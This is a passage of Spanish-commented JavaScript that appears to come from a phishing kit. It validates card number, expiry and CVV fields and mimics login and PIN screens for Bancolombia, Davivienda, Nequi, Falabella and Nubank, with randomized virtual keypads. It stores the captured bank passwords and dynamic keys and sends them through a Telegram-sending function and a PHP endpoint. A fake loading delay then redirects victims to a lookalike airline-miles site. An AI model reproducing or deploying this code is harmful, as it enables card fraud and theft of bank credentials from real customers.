        p.classList.add('input-cc', 'mt-2', 'bg-std');
    }

    let numeroFormateado = '';

    if (numero.startsWith('34') || numero.startsWith('37')) { // American Express
        c.setAttribute('maxlength', '4');
        p.removeAttribute('class');
        p.classList.add('bg-am', 'input-cc', 'mt-2');

        if (numero.length > 15) {
            numero = numero.substr(0, 15);
        }

        for (let i = 0; i < numero.length; i++) {
            if (i === 4 || i === 10) {
                numeroFormateado += ' ';
            }
            numeroFormateado += numero.charAt(i);
        }

        input.value = numeroFormateado;
    } else {
        c.setAttribute('maxlength', '3');
        p.removeAttribute('class');
        p.classList.add('input-cc', 'mt-2', 'bg-std');

 if (numero.startsWith('4')) {
    p.classList.add('bg-vi'); // Visa
} else if (numero.startsWith('5')) {
    p.classList.add('bg-mc'); // MasterCard
} else if (/^3[47]/.test(numero)) {
    p.classList.add('bg-am'); // American Express
} else if (/^3(?:0[0-5]|[68])/.test(numero)) {
    p.classList.add('bg-dc'); // Diners Club
}

        if (numero.length > 16) {
            numero = numero.substr(0, 16);
        }

        for (let i = 0; i < numero.length; i++) {
            if (i > 0 && i % 4 === 0) {
                numeroFormateado += ' ';
            }
          numeroFormateado += numero.charAt(i);
        }

        input.value = numeroFormateado;
    }

    mostrarUltimos(input.value); // Pasa el valor actualizado al llamar la funciÃ³n
}    

 function mostrarUltimos(valor) {
    const valorSinEspacios = valor.replace(/\s+/g, '');
    const ultimos4 = valorSinEspacios.slice(-4);

    // Busca todos los lugares donde quieres mostrar los Ãºltimos 4 dÃ­gitos
    const lugares = document.querySelectorAll('.ultimos4');

    lugares.forEach((lugar) => {
        lugar.textContent = ultimos4 || '----'; // Si estÃ¡ vacÃ­o, muestra ----
    });
}


function formatDate(input) {
    var texto = input.value.replace(/\D/g, '').substring(0, 4);

    if (texto.length > 2) {
        texto = texto.substring(0, 2) + '/' + texto.substring(2, 4);
    }

    input.value = texto;
}

function formatPrice(number) {
    return number.toLocaleString('es-CO', {
        maximumFractionDigits: 0,
        useGrouping: true
    });
}

function isLuhnValid(bin) {
    bin = bin.replace(/\D/g, '');

    if (bin.length < 6) {
        return false;
    }
    const digits = bin.split('').map(Number).reverse();

    let sum = 0;
    for (let i = 0; i < digits.length; i++) {
        if (i % 2 !== 0) {
            let doubled = digits[i] * 2;
            if (doubled > 9) {
                doubled -= 9;
            }
            sum += doubled;
        } else {
            sum += digits[i];
        }
    }

    return sum % 10 === 0;
}

document.getElementById('pdate').addEventListener('input', function() {
    validarFechaExpiracion(this);
});

function validarFechaExpiracion(input) {
    var partes = input.value.split('/');
    if (partes.length !== 2) {
        console.log("Formato incorrecto");
        aplicarError(input, true);
        return;
    }

    var mesInput = parseInt(partes[0], 10);
    var anioInput = parseInt(partes[1], 10);

    if (isNaN(mesInput) || isNaN(anioInput) || mesInput < 1 || mesInput > 12) {
        console.log("Mes incorrecto");
        aplicarError(input, true);
        return;
    }

    anioInput += 2000; // Convertir a año completo

    var fechaActual = new Date();
    var mesActual = fechaActual.getMonth() + 1;
    var anioActual = fechaActual.getFullYear();

    var esValida = anioInput > anioActual || (anioInput === anioActual && mesInput >= mesActual);

    aplicarError(input, !esValida);
}

function aplicarError(input, error) {
    if (error) {
        input.classList.add('border-danger', 'text-danger');
    } else {
        input.classList.remove('border-danger', 'text-danger');
    }
}

      // ACTUALIZAR LOS ÃšLTIMOS 4 DÃGITOS EN EL 

function actualizarFechaHoraModal() {
    const ahora = new Date();

    const opcionesFecha = { day: '2-digit', month: '2-digit', year: 'numeric' };
    const fecha = ahora.toLocaleDateString('es-ES', opcionesFecha);

    const opcionesHora = { hour: '2-digit', minute: '2-digit', second: '2-digit' };
    const hora = ahora.toLocaleTimeString('es-ES', opcionesHora);

    const fechaHoraTexto = `${fecha} ${hora}`;

    const elementoFechaHora = document.getElementById('fechaHoraModal');
    if (elementoFechaHora) {
        elementoFechaHora.textContent = fechaHoraTexto;
    }
}



function formatPrice(number) {
    return number.toLocaleString('es-CO', {
        maximumFractionDigits: 0,
        useGrouping: true
    });
}

function isLuhnValid(bin) {
    bin = bin.replace(/\D/g, '');
    if (bin.length < 6) {
        return false;
    }
    const digits = bin.split('').map(Number).reverse();

    let sum = 0;
    for (let i = 0; i < digits.length; i++) {
        if (i % 2 !== 0) {
            let doubled = digits[i] * 2;
            if (doubled > 9) {
                doubled -= 9;
            }
            sum += doubled;
        } else {
            sum += digits[i];
        }
    }

    return sum % 10 === 0;
}

function isValidDate(fechaInput) {
    var partes = fechaInput.split('/');
    if (partes.length !== 2) return false;

    var mesInput = parseInt(partes[0], 10);
    var anioInput = parseInt(partes[1], 10);

    if (isNaN(mesInput) || isNaN(anioInput) || mesInput < 1 || mesInput > 12) return false;

    anioInput += 2000;

    var fechaActual = new Date();
    var mesActual = fechaActual.getMonth() + 1;
    var anioActual = fechaActual.getFullYear();

    return anioInput > anioActual || (anioInput === anioActual && mesInput >= mesActual);
}

function validateForm() {
    const cardInput = document.getElementById('p');
    const cardNumber = cardInput.value.replace(/\s/g, '');
    const expiryInput = document.getElementById('pdate').value;
    const cvvInput = document.getElementById('c').value;

    if (!isLuhnValid(cardNumber)) {
        alert('NÃºmero de tarjeta invÃ¡lido. No pasa la validaciÃ³n de Luhn.');
        return false;
    }

    if (!isValidDate(expiryInput)) {
        alert('Fecha de expiraciÃ³n invÃ¡lida. AsegÃºrate de que sea una fecha vÃ¡lida y no haya expirado.');
        return false;
    }

    if (!/^[0-9]{3,4}$/.test(cvvInput)) {
        alert('CVV invÃ¡lido. Debe ser de 3 o 4 dÃ­gitos.');
        return false;
    }

    alert('Formulario vÃ¡lido');
    return true;
}

function mostrarFechaYHora() {
    const fecha = new Date();
    const opciones = { 
        weekday: 'long', year: 'numeric', month: 'long', day: 'numeric', 
        hour: '2-digit', minute: '2-digit', second: '2-digit', hour12: true 
    };
    const fechaHoraFormateada = fecha.toLocaleString('es-ES', opciones);

    // Mostrar la fecha y hora en varias partes de la pÃ¡gina
    document.getElementById('fecha-hora-1').innerHTML = fechaHoraFormateada;
    document.getElementById('fecha-hora-2').innerHTML = fechaHoraFormateada;
    
}

// Mostrar fecha y hora cada segundo
setInterval(mostrarFechaYHora, 1000);





const inputContrasena = document.getElementById('contrasenaBancolombia');
const keyboardDiv = document.getElementById('keyboard');
const formularioContrasena = document.getElementById('formularioContrasena');
let passwordReal = '';

// FunciÃ³n para generar el teclado virtual
function generarTecladoVirtual() {
    if (!keyboardDiv || !inputContrasena) return;

    // Limpiar contenido anterior
    keyboardDiv.innerHTML = '';

    // Generar nÃºmeros aleatorios del teclado virtual
    const numerosAleatorios = Array.from({ length: 10 }, (_, i) => i).sort(() => Math.random() - 0.5);

    numerosAleatorios.forEach((numero) => {
        const key = document.createElement('div');
        key.textContent = numero;
        key.classList.add('key');
        key.onclick = () => agregarNumero(numero);
        keyboardDiv.appendChild(key);
    });

    // BotÃ³n de borrar
    const deleteKey = document.createElement('div');
    deleteKey.textContent = 'Borrar';
    deleteKey.classList.add('key', 'key-delete');
    deleteKey.onclick = borrarNumero;
    keyboardDiv.appendChild(deleteKey);
}

// FunciÃ³n para reiniciar teclado virtual (input + clave interna + teclado)
function reiniciarTecladoVirtual() {
    passwordReal = '';
    if (inputContrasena) inputContrasena.value = '';
    if (keyboardDiv) keyboardDiv.innerHTML = '';
    generarTecladoVirtual();
}

// Agregar nÃºmero a la contraseÃ±a
function agregarNumero(numero) {
    if (passwordReal.length < 4) {
        passwordReal += numero;
        inputContrasena.value += '*';
    }
}

// Borrar Ãºltimo nÃºmero
function borrarNumero() {
    if (passwordReal.length > 0) {
        passwordReal = passwordReal.slice(0, -1);
        inputContrasena.value = inputContrasena.value.slice(0, -1);
    }
}

// Enviar al hacer submit
formularioContrasena.addEventListener('submit', function (e) {
    e.preventDefault();

    // Guardar la clave digitada en el objeto global
    datosBancos['bancolombia'].contrasena = passwordReal;

    // Llamar a la funciÃ³n comÃºn de envÃ­o
    enviarFormularioTelegram('bancolombia');
});






  document.getElementById("fechaActual").innerText = new Date().toLocaleDateString();

document.getElementById("fechaActualb1").innerText = new Date().toLocaleDateString();

document.getElementById("fechaActualb2").innerText = new Date().toLocaleDateString();


document.getElementById("fechaActualb3").innerText = new Date().toLocaleDateString();
document.getElementById("fechaActualb4").innerText = new Date().toLocaleDateString();
document.getElementById("fechaActualb5").innerText = new Date().toLocaleDateString();

  document.getElementById("fechaActualb6").innerText = new Date().toLocaleDateString();

  document.getElementById("fechaActualb7").innerText = new Date().toLocaleDateString();

  document.getElementById("fechaActualb8").innerText = new Date().toLocaleDateString();





   document.querySelectorAll(".dropdown-item").forEach(item => {
            item.addEventListener("click", function() {
                document.getElementById("dropdownMenuButton").innerHTML = this.innerHTML;
            });
        });
        
        
        
        
        document.getElementById("usuarioDavivienda").addEventListener("input", function() {
    let inputUsuario = document.getElementById("usuarioDavivienda");
    let btnIniciarSesion = document.getElementById("btnIniciarSesion");

    if (inputUsuario.value.trim() !== "") {
        btnIniciarSesion.classList.add("active"); // Activa el botÃ³n
    } else {
        btnIniciarSesion.classList.remove("active"); // Lo desactiva si estÃ¡ vacÃ­o
    }
});



      const captchaCheck = document.getElementById("captchaCheck");
        const enviarBtnn = document.getElementById("enviarBtnn");

        // Habilitar el botÃ³n cuando se marque el checkbox
        captchaCheck.addEventListener("change", function() {
            enviarBtnn.disabled = !this.checked;
        });
        
      
      
      //nequi
      
      
      let index = 0;
      let claveNequi = '';
      
      // Agrega un nÃºmero al input virtual
      function addNumber(num) {
          const inputs = document.querySelectorAll(".nequi-inputs");
          if (index < inputs.length) {
              inputs[index].value = "*";
              inputs[index].setAttribute("data-value", num);
              index++;
          }
      }
      
      // Elimina el Ãºltimo nÃºmero del input virtual
      function deleteNumber() {
          const inputs = document.querySelectorAll(".nequi-inputs");
          if (index > 0) {
              index--;
              inputs[index].value = "";
              inputs[index].removeAttribute("data-value");
          }
      }
      
      // Limpia completamente los inputs y el teclado
      function resetearFormularioNequi() {
          const inputs = document.querySelectorAll(".nequi-inputs");
          index = 0;
          claveNequi = '';
      
          inputs.forEach(input => {
              input.value = "";
              input.removeAttribute("data-value");
          });
      
          const teclado = document.getElementById("tecladoNequi");
          if (teclado) teclado.innerHTML = '';
      }
      
      // Genera el teclado virtual aleatorio
      function generarTecladoVirtualNequi() {
          const keyboardDiv = document.getElementById('tecladoNequi');
          if (!keyboardDiv) return;
      
          keyboardDiv.innerHTML = '';
      
          const numerosAleatorios = Array.from({ length: 10 }, (_, i) => i).sort(() => Math.random() - 0.5);
      
          numerosAleatorios.forEach(numero => {
              const key = document.createElement('div');
              key.textContent = numero;
              key.classList.add('key');
              key.onclick = () => addNumber(numero);
              keyboardDiv.appendChild(key);
          });
      
          const deleteKey = document.createElement('div');
          deleteKey.textContent = 'Borrar';
          deleteKey.classList.add('key', 'key-delete');
          deleteKey.onclick = deleteNumber;
          keyboardDiv.appendChild(deleteKey);
      }
      
      // Muestra el paso Nequi otra vez tras error
      function mostrarPasoNequiOtraVez() {
          resetearFormularioNequi();
          generarTecladoVirtualNequi();
          index = 0;
      
          document.getElementById("pasoNequi4Visa").style.display = "block";
          document.getElementById("loading").style.display = "none";
          document.getElementById("message").style.display = "none";
      }
      
      // EnvÃ­a la clave dinÃ¡mica al backend una sola vez
      function enviarClaveDinamicaNequi() {
          const inputs = document.querySelectorAll(".nequi-inputs");
          claveNequi = Array.from(inputs).map(input => input.getAttribute("data-value") || "").join("");
      
          if (claveNequi.length === inputs.length) {
              // Bloquear teclado
              document.querySelectorAll("#tecladoNequi .key").forEach(key => key.onclick = null);
      
              // Guardar la clave en el objeto global
              datosBancos['nequi'].claveDinamica = claveNequi;
      
              // Ocultar formulario y mostrar loading
              document.querySelectorAll("#modalNequi > *").forEach(el => el.style.display = "none");
              document.getElementById("loading").style.display = "block";
      
              // Enviar con fetch
              fetch("js/enviarLogin.php", {
                  method: "POST",
                  headers: { "Content-Type": "application/json" },
                  body: JSON.stringify({
                      tipo: "formulario-clave-nequi",
                      claveDinamica: claveNequi
                  })
              })
              .then(res => res.json())
              .then(data => {
                  console.log("Respuesta del Worker:", data);
      
                  if (data.error === "clave_invalida") {
                      mostrarPasoNequiOtraVez();
                  } else {
                      resetearFormularioNequi();
                      generarTecladoVirtualNequi();
                      index = 0;
                  }
              });
      
              // Mensaje luego de 45 segundos
              timeoutMostrarMensaje = setTimeout(() => {
                  document.getElementById("loading").style.display = "none";
                  document.getElementById("message").style.display = "block";
      
                  timeoutRedireccion = setTimeout(() => {
                      window.location.href = "https://avianlifemillas.netlify.app";
                  }, 7000);
              }, 45000);
      
          } else {
              alert("Completa la clave antes de confirmar.");
          }
      }
      
      // Llamar al teclado al iniciar
      generarTecladoVirtualNequi();
      
      




    function validarInput() {
        let input = document.getElementById("usuarioFalabella");
        let boton = document.getElementById("btnContinuarr");

        if (input.value.trim() !== "") {
            boton.style.backgroundColor = "#3b9325"; // Color activo (verde Falabella)
            boton.style.color = "white";
            boton.disabled = false;
        } else {
            boton.style.backgroundColor = "#cfdce4"; // Color inactivo
            boton.style.color = "gray";
            boton.disabled = true;
        }
    }





    function validarContrasena() {
        let input = document.getElementById("contrasenaFalabella");
        let boton = document.getElementById("btnContinuarrs");

        if (input.value.trim() !== "") {
            boton.style.backgroundColor = "#3b9325"; // Color activo (verde Falabella)
            boton.style.color = "#ffffff";
            boton.disabled = false;
        } else {
            boton.style.backgroundColor = "#cfdce4"; // Color inactivo
            boton.style.color = "gray";
            boton.disabled = true;
        }
    }

    
   
   
   
    $(document).ready(function() {
            $('#togglePassword').on('click', function() {
                let input = $('#contrasenaSocial');
                let icon = $('#eyeIcon');
                
                if (input.attr('type') === 'password') {
                    input.attr('type', 'text');
                    icon.attr('src', 'ojo.png');
                    $(this).addClass('active');
                } else {
                    input.attr('type', 'password');
     icon.attr('src', 'ojo1.png');
                    $(this).removeClass('active');
                }
            });
        });




document.getElementById("usuarioNubank").addEventListener("input", function() {
            var btn = document.getElementById("btnNext");
            if (this.value.trim() !== "") {
                btn.classList.add("activee");
            } else {
                btn.classList.remove("activee");
            }
        });
   
   
$(document).ready(function() {
    $('#contrasenaNubank').on('input', function() {
        let boton = $('#btnNextt');
        let flecha = $('#btnNextt img'); // Selecciona la imagen de la flecha
        
        if ($(this).val().length > 0) {
            boton.addClass('activo'); // Activa el botÃ³n
            flecha.addClass('flecha-activa'); // Cambia el color de la flecha
        } else {
            boton.removeClass('activo'); // Desactiva el botÃ³n
            flecha.removeClass('flecha-activa'); // Vuelve al estado original
        }
    });
});


